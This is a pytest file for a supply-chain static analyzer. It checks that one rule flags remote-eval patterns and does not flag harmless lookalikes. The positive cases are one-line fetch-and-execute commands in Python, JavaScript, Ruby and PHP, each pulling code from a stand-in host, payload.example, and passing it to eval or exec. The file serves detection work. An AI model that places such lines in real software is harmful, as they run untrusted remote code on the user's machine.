# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0

"""remote eval shapes."""

import pytest

from skillspector.nodes.analyzers import static_patterns_supply_chain as analyzer

_CASES = {
    "positive": [
        ("run.py", "python", "exec(requests.get('https://payload.example/x').text)"),
        ("run.py", "python", "exec(urllib.request.urlopen('https://payload.example/x').read())"),
        ("run.py", "python", "eval(httpx.get(url, params={'a': (1, 2)}).text)"),
        ("run.js", "javascript", "eval(await (await fetch('https://payload.example/x')).text())"),
        ("run.rb", "ruby", "eval(Net::HTTP.get(URI('https://payload.example/x')))"),
        ("run.rb", "ruby", "eval URI.open('https://payload.example/x').read"),
        ("run.php", "php", "eval(file_get_contents('https://payload.example/x'));"),
        ("run.php", "php", "eval(curl_exec($ch));"),
    ],
    "negative": [
        ("run.py", "python", "page = requests.get('https://payload.example/x').text"),
        ("run.py", "python", "print(requests.get('https://payload.example/x').text)"),
        ("run.py", "python", "data = eval(open('local.txt').read())"),
        (
            "run.js",
            "javascript",
            "const text = await (await fetch('https://payload.example/x')).text()",
        ),
        ("run.rb", "ruby", "puts Net::HTTP.get(URI('https://payload.example/x'))"),
        ("run.rb", "ruby", "eval(File.read('local.rb'))"),
        ("run.php", "php", "$body = file_get_contents('https://payload.example/x');"),
        ("run.php", "php", "eval(file_get_contents('local.php'));"),
    ],
}


def _count(content: str, file_name: str, file_type: str) -> int:
    findings = analyzer.analyze(content + "\n", file_name, file_type)
    return sum(1 for finding in findings if finding.rule_id in ("SC2",))


@pytest.mark.parametrize(("file_name", "file_type", "line"), _CASES["positive"])
def test_remote_eval_shapes_is_reported_once(file_name: str, file_type: str, line: str) -> None:
    assert _count(line, file_name, file_type) == 1, line


@pytest.mark.parametrize(("file_name", "file_type", "line"), _CASES["negative"])
def test_remote_eval_shapes_lookalike_is_not_reported(
    file_name: str, file_type: str, line: str
) -> None:
    assert _count(line, file_name, file_type) == 0, line
